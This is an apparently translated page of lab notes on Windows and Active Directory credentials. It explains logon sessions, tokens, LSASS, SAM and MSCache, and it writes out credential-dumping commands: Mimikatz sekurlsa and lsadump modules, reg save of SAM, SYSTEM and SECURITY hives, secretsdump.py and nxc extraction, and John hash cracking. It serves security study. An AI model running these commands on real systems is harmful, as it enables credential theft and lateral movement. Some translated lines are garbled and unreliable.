---
description: >-
  Windows and Active Directory credential notes covering LSASS, SAM, MSCache, access tokens, impersonation tokens, LogonSessions, registry hives, and Mimikatz.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Credentials and Tokens

Credential-focused Active Directory notes for Windows authentication, LSASS memory, SAM extraction, cached domain credentials, token analysis, and post-exploitation workflows.

## Contents

| Topic | Scope |
| --- | --- |
| [Windows Authentication](#windows-authentication-and-authorization) | Active Directory security notes for Authentication and authorization in Windows, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Interactive Authentication](#interactive-authentication) | Active Directory security notes for Interactive authentication, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Non-Interactive Authentication](#non-interactive-authentication) | Active Directory security notes for Non-interactive authentication, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Logon Sessions](#logon-session-observation) | Active Directory security notes for Observing login sessions, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Access Token](#access-token) | Active Directory security notes for Access token, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Primary and Impersonation Tokens](#primary-and-impersonation-tokens) | Active Directory security notes for Primary and Impersonation Tokens, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Process Explorer Tokens](#token-observation-with-process-explorer) | Active Directory security notes for Observing tokens with Process Explorer, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [LSASS Credentials](#lsass-memory-credential-access) | Active Directory security notes for Access to in-memory credentials: LSASS, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [LogonSessions](#observation-with-logonsessions) | Active Directory security notes for Observing sessions with LogonSessions, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Local Privilege Example](#local-privilege-example) | Active Directory security notes for Local Privilege Example, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [LSASS and SAM Dumping](#lsass-and-sam-dump-on-windows) | Active Directory security notes for Extraction of LSASS and SAM on Windows, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [SAM Database Dump](#sam-database-dump) | Active Directory security notes for Extraction of the SAM database, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [SAM from Registry Files](#sam-extraction-from-registry-files) | Active Directory security notes for SAM extraction with registry files, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [LSASS via Task Manager](#lsass-dump-via-task-manager) | Active Directory security notes for Extracting LSASS via Task Manager, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Extraction from Linux](#extraction-from-linux) | Active Directory security notes for Extracting from Linux, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [Cached Domain Credentials](#cached-domain-credentials-mscache) | Active Directory security notes for Cached domain credentials: MSCache, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [MSCache with Mimikatz](#cached-credential-dump-with-mimikatz) | Active Directory security notes for Extracting the credential cache with Mimikatz, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [MSCache from Registry Hives](#mscache-extraction-from-registry-hives) | Active Directory security notes for Extracting MSCache from registry hives, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |
| [SAM, LSASS, LSA, MSCache](#difference-between-sam-lsass-lsa-and-mscache) | Active Directory security notes for Difference between SAM, LSASS, LSA and MSCache, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps. |

## Authentication and authorization in Windows <a href="#windows-authentication-and-authorization" id="windows-authentication-and-authorization"></a>

<details>

<summary>Ressources</summary>

{% embed url="https://learn.microsoft.com/en-us/windows/win32/secauthz/access-tokens" %}

{% embed url="https://learn.microsoft.com/en-us/windows-server/security/windows-authentication/credentials-processes-in-windows-authentication#BKMK_CrentialInputForUserLogon" %}

</details>

> **Background**: This section explains how Windows handles authentication, login sessions, access tokens, and in-memory or cached credentials. The manipulations described are carried out in an **authorized laboratory** in order to understand the risks linked to the compromise of a Windows workstation in an Active Directory domain.

### General principle <a href="#windows-authentication-and-authorization-general-principle" id="windows-authentication-and-authorization-general-principle"></a>

When a user authenticates correctly on Windows, the system creates a **logon session**, that is to say a connection session.

The authentication packet then transmits information to the **LSA**, or **Local Security Authority**.

The LSA uses this information to create an **access token** associated with the new user.

This token notably contains:

* the identity of the user;
* the groups to which he belongs;
* its privileges;
* its level of integrity;
* a local unique credential called **LUID**;
* the security context of the session.

The **LUID**, or **Locally Unique Identifier**, allows you to locally identify a connection session.

---

## Interactive authentication <a href="#interactive-authentication" id="interactive-authentication"></a>

### Definition <a href="#interactive-authentication-definition" id="interactive-authentication-definition"></a>

Authentication is said to be **interactive** when the user directly provides their connection information.

Examples:

* connection via the Windows login screen;
* local session opening;
* direct entry of a username and password.

In this case, the **LSA** performs interactive authentication.

If authentication succeeds:

1. a logon session is created;
2. credentials are stored for the session;
3. an access token is generated;
4. processes launched by the user inherit this security context.

<figure><img src="../../.gitbook/assets/image (3287).png" alt="" width="384"><figcaption></figcaption></figure>

---

## Non-interactive authentication <a href="#non-interactive-authentication" id="non-interactive-authentication"></a>

### Definition <a href="#non-interactive-authentication-definition" id="non-interactive-authentication-definition"></a>

Non-interactive authentication is used after successful interactive authentication.

In this case, the user does not re-enter their credentials.

Windows reuses already established information to access network services.

Examples:

* access to an SMB share;
* connection to another machine;
* access to a remote service;
* Using Kerberos to query a service ticket.

<figure><img src="../../.gitbook/assets/image (3288).png" alt="" width="370"><figcaption></figcaption></figure>

### Example in the lab <a href="#non-interactive-authentication-example-in-the-lab" id="non-interactive-authentication-example-in-the-lab"></a>

From an authenticated session, you can access an administrative share:

```bash
cd //WS01/c$
```

If the user has the necessary rights, Windows does not necessarily ask for the credentials again.

The system reuses the existing session and network authentication mechanism, often via Kerberos.

{% embed url="https://learn.microsoft.com/en-us/sysinternals/downloads/logonsessions" %}

---

## Observing login sessions <a href="#logon-session-observation" id="logon-session-observation"></a>

### LogonSessions Tool <a href="#logon-session-observation-logonsessions-tool" id="logon-session-observation-logonsessions-tool"></a>

To see the connection sessions present on the machine, we use the tool:

```bash
./logonsessions.exe
```

This tool allows you to observe the different active sessions on the system.

We can see, for example:

* a standard user session;
* an administrator session;
* a network session;
* a service session.

<figure><img src="../../.gitbook/assets/image (3290).png" alt=""><figcaption></figcaption></figure>

### Show related processes <a href="#logon-session-observation-show-related-processes" id="logon-session-observation-show-related-processes"></a>

To view processes related to logon sessions:

```bash
./logonsessions.exe -p
```

The `-p` option allows you to associate processes with login sessions.

This helps understand which processes use which security context.

<figure><img src="../../.gitbook/assets/image (3291).png" alt=""><figcaption></figcaption></figure>

### Example observation <a href="#logon-session-observation-example-observation" id="logon-session-observation-example-observation"></a>

In the lab, when a domain administrator connects to a remote share:

```bash
cd //WS01/c$
```

<figure><img src="../../.gitbook/assets/image (3293).png" alt=""><figcaption></figcaption></figure>

We can observe a session of the type:

```bash
Logon Type : Network
Authentication Package : Kerberos
```

This indicates that network access was achieved via Kerberos.

<figure><img src="../../.gitbook/assets/image (3294).png" alt=""><figcaption></figcaption></figure>

---

## Access token <a href="#access-token" id="access-token"></a>

### Definition <a href="#access-token-definition" id="access-token-definition"></a>

An **access token** is a Windows object that describes the security context of a process or thread.

When a user logs in, Windows checks their credentials.

If the authentication is successful, the system generates an access token.

Each process launched on behalf of this user receives a copy of this token.

### Content of a token <a href="#access-token-content-of-a-token" id="access-token-content-of-a-token"></a>

A token can contain:

* the user's SID;
* group SIDs;
* privileges;
* the level of integrity;
* the token type;
* the associated session logon;
* UAC elevation related information.

### Usefulness of the token <a href="#access-token-usefulness-of-the-token" id="access-token-usefulness-of-the-token"></a>

Windows uses the token to determine whether a process or thread can access a secure object.

Examples of secure objects:

* file ;
* folder;
* registry key;
* service ;
* processus ;
* network sharing;
* Active Directory object.

When a process tries to access a resource, Windows compares:

```bash
User token
        ↓
Object permissions
        ↓
Access allowed or denied
```

{% embed url="https://learn.microsoft.com/en-us/sysinternals/downloads/process-explorer" %}

---

## Primary and Impersonation Tokens <a href="#primary-and-impersonation-tokens" id="primary-and-impersonation-tokens"></a>

### Primary Token <a href="#primary-and-impersonation-tokens-primary-token" id="primary-and-impersonation-tokens-primary-token"></a>

Each process has a **primary token**.

This token describes the security context of the user account associated with the process.

By default, Windows uses this token when a process interacts with a secure object.

### Impersonation Token <a href="#primary-and-impersonation-tokens-impersonation-token" id="primary-and-impersonation-tokens-impersonation-token"></a>

A thread can also use an **impersonation token**.

Impersonation allows a thread to temporarily act with the security context of another user or client.

A thread that impersonates a client can therefore have:

* a primary token;
* an impersonation token.

---

## Observing tokens with Process Explorer <a href="#token-observation-with-process-explorer" id="token-observation-with-process-explorer"></a>

### Launch Process Explorer <a href="#token-observation-with-process-explorer-launch-process-explorer" id="token-observation-with-process-explorer-launch-process-explorer"></a>

We launch Process Explorer in an administrator PowerShell session:

```powershell
./procexp64.exe
```

Then, we also open a `cmd` without administrator rights.

This allows us to compare:

* high process;
* a non-high process;
* the associated tokens;
* the privileges available.

<figure><img src="../../.gitbook/assets/image (3295).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (3296).png" alt=""><figcaption></figcaption></figure>

### Check the token of a process <a href="#token-observation-with-process-explorer-check-the-token-of-a-process" id="token-observation-with-process-explorer-check-the-token-of-a-process"></a>

In Process Explorer:

```bash
Process -> Properties -> Security
```

In this tab, you can see:

* the user associated with the process;
* groups;
* privileges;
* the level of integrity;
* the logon session.

### Example in the lab <a href="#token-observation-with-process-explorer-example-in-the-lab" id="token-observation-with-process-explorer-example-in-the-lab"></a>

Examples of observed logon sessions:

```bash
Administrator : Logon session 9d72b1
user1          : Logon session 955ec3
```

This shows that each session has its own security context.

<figure><img src="../../.gitbook/assets/image (3297).png" alt=""><figcaption></figcaption></figure>

---

## Access to in-memory credentials: LSASS <a href="#lsass-memory-credential-access" id="lsass-memory-credential-access"></a>

### What is LSASS? <a href="#lsass-memory-credential-access-what-is-lsass" id="lsass-memory-credential-access-what-is-lsass"></a>

**LSASS**, or **Local Security Authority Subsystem Service**, is a critical Windows process.

Its process is:

```bash
lsass.exe
```

LSASS manages in particular:

* local authentication;
* user sessions;
* tokens;
* some credentials;
* the secrets necessary for authentication mechanisms.

### Why LSASS is sensitive <a href="#lsass-memory-credential-access-why-lsass-is-sensitive" id="lsass-memory-credential-access-why-lsass-is-sensitive"></a>

If an attacker gains administrator privileges on a machine, he can attempt to access LSASS memory.

In a lab, this allows you to understand what types of information can be present in memory.

Depending on the configuration, we can find:

* NTLM hashes;
* Kerberos tickets;
* session information;
* cached credentials;
* traces of previous connections.

---

## Observing sessions with LogonSessions <a href="#observation-with-logonsessions" id="observation-with-logonsessions"></a>

From a PowerShell launched on the machine, you can execute:

```bash
./logonsession64.exe
```

In the lab, we can observe that certain information linked to users in the domain is present in memory, for example in the form of a session:

```bash
Cached Interactive
```

This indicates that a user has already authenticated on the machine and that Windows retains some information necessary for the session to function.

<figure><img src="../../.gitbook/assets/{1E889706-DAAC-468A-997A-15DAC5F80399}.png" alt=""><figcaption></figcaption></figure>

---

## Local Privilege Example <a href="#local-privilege-example" id="local-privilege-example"></a>

### Add a domain user to the local Administrators group <a href="#local-privilege-example-add-a-domain-user-to-the-local-administrators-group" id="local-privilege-example-add-a-domain-user-to-the-local-administrators-group"></a>

In the lab, you can add `user1` to the local administrators group:

```bash
net localgroup administradores whoami/user1 /add
```

Depending on the system language, the group may be called:

```bash
Administrators
Administrators
Administrators
```

This step allows `user1` to gain local privileges on the machine.

### Objective <a href="#local-privilege-example-objective" id="local-privilege-example-objective"></a>

With local administrator privileges, a user can access more sensitive information on the workstation.

This potentially includes:

* protected processes;
* system files;
* certain registry areas;
* sessions in memory;
* local secrets.

---

## Extraction of LSASS and SAM on Windows <a href="#lsass-and-sam-dump-on-windows" id="lsass-and-sam-dump-on-windows"></a>

### Execution in the lab <a href="#lsass-and-sam-dump-on-windows-execution-in-the-lab" id="lsass-and-sam-dump-on-windows-execution-in-the-lab"></a>

In the lab, we open several PowerShell sessions:

* two sessions with a local administrator;
* a session with a domain administrator.

<figure><img src="../../.gitbook/assets/{F97C5D39-C7C3-4FB7-9D35-91D6C6B0DF0B}.png" alt=""><figcaption></figcaption></figure>

Then, we launch the tool from a local administrator PowerShell:

```bash
./mimikats.exe
```

<figure><img src="../../.gitbook/assets/{5FA0A2F7-2F2D-4D33-88A3-3A77A6B505B3}.png" alt=""><figcaption></figcaption></figure>

### Show session information <a href="#lsass-and-sam-dump-on-windows-show-session-information" id="lsass-and-sam-dump-on-windows-show-session-information"></a>

In the tool:

```powershell
sekurlsa::logonpasswords
```

This command displays information related to authentication sessions present in memory.

Depending on the context, we can see information like:

* connected users;
* domain;
* authentication type;
* hashes ;
* Kerberos-related tickets or items;
* interactive or network sessions.

<figure><img src="../../.gitbook/assets/image (3298).png" alt=""><figcaption></figcaption></figure>

### Crack an NTLM hash <a href="#lsass-and-sam-dump-on-windows-crack-an-ntlm-hash" id="lsass-and-sam-dump-on-windows-crack-an-ntlm-hash"></a>

If an NTLM hash is retrieved from the lab, it can be tested with John:

```bash
john --format=NT admin.hash
```

This helps illustrate the risk of weak or reused passwords.

<figure><img src="../../.gitbook/assets/{5281B1A9-6539-479E-B32F-E7940E736221}.png" alt=""><figcaption></figcaption></figure>

---

## Extraction of the SAM database <a href="#sam-database-dump" id="sam-database-dump"></a>

### What is SAM? <a href="#sam-database-dump-what-is-sam" id="sam-database-dump-what-is-sam"></a>

The **SAM**, or **Security Account Manager**, is a local Windows database containing the machine's local accounts.

It contains information related to:

* to local users;
* to local groups;
* local account hashes.

### Access required <a href="#sam-database-dump-access-required" id="sam-database-dump-access-required"></a>

To access SAM, elevated privileges are required.

In the lab, we use:

```bash
privilege::debug

token::elevate
```

The objective is to move into a more privileged context in order to access local secrets.

<figure><img src="../../.gitbook/assets/{4114D558-5DFC-47E4-B42F-C62F694DB477}.png" alt=""><figcaption></figcaption></figure>

### SAM Dump <a href="#sam-database-dump-sam-dump" id="sam-database-dump-sam-dump"></a>

In the lab:

```bash
lsadump::sam
```

This command allows you to extract information from the local SAM database.

<figure><img src="../../.gitbook/assets/{9D4AA135-7EFE-4A48-9F49-26BD3789698E}.png" alt=""><figcaption></figcaption></figure>

---

## SAM extraction with registry files <a href="#sam-extraction-from-registry-files" id="sam-extraction-from-registry-files"></a>

### Back up SAM and SYSTEM hives <a href="#sam-extraction-from-registry-files-back-up-sam-and-system-hives" id="sam-extraction-from-registry-files-back-up-sam-and-system-hives"></a>

From Windows:

```bash
reg save hklm/sam sam.save
```

Then:

```bash
reg save hklm/system system.save
```

These files are then transferred to a Linux machine for offline analysis.

### Analysis with Impacket <a href="#sam-extraction-from-registry-files-analysis-with-impacket" id="sam-extraction-from-registry-files-analysis-with-impacket"></a>

On Linux:

```bash
secretsdump.py -sam sam.save -system system.save LOCAL
```

This command extracts local hashes from backed-up registry hives.

<figure><img src="../../.gitbook/assets/image (3299).png" alt=""><figcaption></figcaption></figure>

---

## Extracting LSASS via Task Manager <a href="#lsass-dump-via-task-manager" id="lsass-dump-via-task-manager"></a>

### Creation of the dump <a href="#lsass-dump-via-task-manager-creation-of-the-dump" id="lsass-dump-via-task-manager-creation-of-the-dump"></a>

In Windows:

```bash
Task Manager -> Details -> lsass.exe -> Create dump file
```

<figure><img src="../../.gitbook/assets/image (3300).png" alt=""><figcaption></figcaption></figure>

The file is usually created in:

* C:/Users/user1/AppData/Local/Temp

<figure><img src="../../.gitbook/assets/image (3301).png" alt="" width="481"><figcaption></figcaption></figure>

### Analysis you dump with Mimikatz <a href="#lsass-dump-via-task-manager-analysis-you-dump-with-mimikatz" id="lsass-dump-via-task-manager-analysis-you-dump-with-mimikatz"></a>

Run:

```powershell
./mimikatz.exe
```

Then we load the dump:

```bash
sekurlsa::minidump C:/Users/user1/AppData/Local/Temp/lsass.DMP

sekurlsa::logonPasswords
```

This allows the information present in the memory dump to be analyzed.

<figure><img src="../../.gitbook/assets/image (3302).png" alt=""><figcaption></figcaption></figure>

---

## Extracting from Linux <a href="#extraction-from-linux" id="extraction-from-linux"></a>

### With Impacket <a href="#extraction-from-linux-with-impacket" id="extraction-from-linux-with-impacket"></a>

If you have valid credentials with the necessary rights, you can use:

```bash
secretsdump.py user1:Password@172.16.0.10
```

This command attempts to extract the secrets accessible on the remote machine.

<figure><img src="../../.gitbook/assets/image (3303).png" alt=""><figcaption></figcaption></figure>

### With NetExec / CrackMapExec <a href="#extraction-from-linux-with-netexec-crackmapexec" id="extraction-from-linux-with-netexec-crackmapexec"></a>

Depending on the tool used, the command can be executed with `nxc`.

SAM extraction:

```bash
nxc smb 172.16.0.10 -u user1 -p 'Password' --sam
```

<figure><img src="../../.gitbook/assets/image (3304).png" alt=""><figcaption></figcaption></figure>

LSA extraction:

```bash
nxc smb 172.16.0.10 -u user1 -p 'Password' --lsa
```

These commands require appropriate permissions on the target machine.

<figure><img src="../../.gitbook/assets/image (3305).png" alt=""><figcaption></figcaption></figure>

---

## Cached domain credentials: MSCache <a href="#cached-domain-credentials-mscache" id="cached-domain-credentials-mscache"></a>

### Principle <a href="#cached-domain-credentials-mscache-principle" id="cached-domain-credentials-mscache-principle"></a>

Windows can store cached domain credentials.

This allows a user to log in to a machine even if the domain controller is not reachable.

This mechanism is called:

```
MSCache
```

or more precisely:

```
MSCache v2
```

### Why it matters <a href="#cached-domain-credentials-mscache-why-it-matters" id="cached-domain-credentials-mscache-why-it-matters"></a>

If a domain user has already logged in to a machine, Windows can maintain a specific hash allowing offline authentication.

In a local compromise scenario, this information may become sensitive.

---

## Extracting the credential cache with Mimikatz <a href="#cached-credential-dump-with-mimikatz" id="cached-credential-dump-with-mimikatz"></a>

In the lab, we run:

```bash
./mimikatz.exe

privilege::debug
token::elevate

lsadump::cache
```

This command displays the MSCache v2 entries present on the machine.

<figure><img src="../../.gitbook/assets/image (3306).png" alt=""><figcaption></figcaption></figure>

---

## Extracting MSCache from registry hives <a href="#mscache-extraction-from-registry-hives" id="mscache-extraction-from-registry-hives"></a>

### Save the necessary hives <a href="#mscache-extraction-from-registry-hives-save-the-necessary-hives" id="mscache-extraction-from-registry-hives-save-the-necessary-hives"></a>

From Windows:

```bash
reg save hklm/system system.save
```

Then:

```bash
reg save hklm/security security.save
```

We then transfer the files to Linux.

### Extraction with Impacket <a href="#mscache-extraction-from-registry-hives-extraction-with-impacket" id="mscache-extraction-from-registry-hives-extraction-with-impacket"></a>

On Linux:

```bash
secretsdump.py -system system.save -security security.save LOCAL
```

This command extracts MSCache information into a usable format.

<figure><img src="../../.gitbook/assets/image (3307).png" alt=""><figcaption></figcaption></figure>

### Crack with John <a href="#mscache-extraction-from-registry-hives-crack-with-john" id="mscache-extraction-from-registry-hives-crack-with-john"></a>

To crack an MSCache v2 hash with John:

```bash
john --format=mscash2 hash
```

<figure><img src="../../.gitbook/assets/image (3308).png" alt=""><figcaption></figcaption></figure>

---

## Difference between SAM, LSASS, LSA and MSCache <a href="#difference-between-sam-lsass-lsa-and-mscache" id="difference-between-sam-lsass-lsa-and-mscache"></a>

| Element | Role                           | Main content                                  |
| ------- | ------------------------------ | --------------------------------------------- |
| SAM     | Local Windows account database | Local account hashes                          |
| LSASS   | Windows Security Process       | Sessions, tokens, secrets in memory           |
| LSA     | Local Safety Authority         | Managing authentication and security policies |
| MSCache | Domain connection cache        | Domain Account Cache Hashes                   |
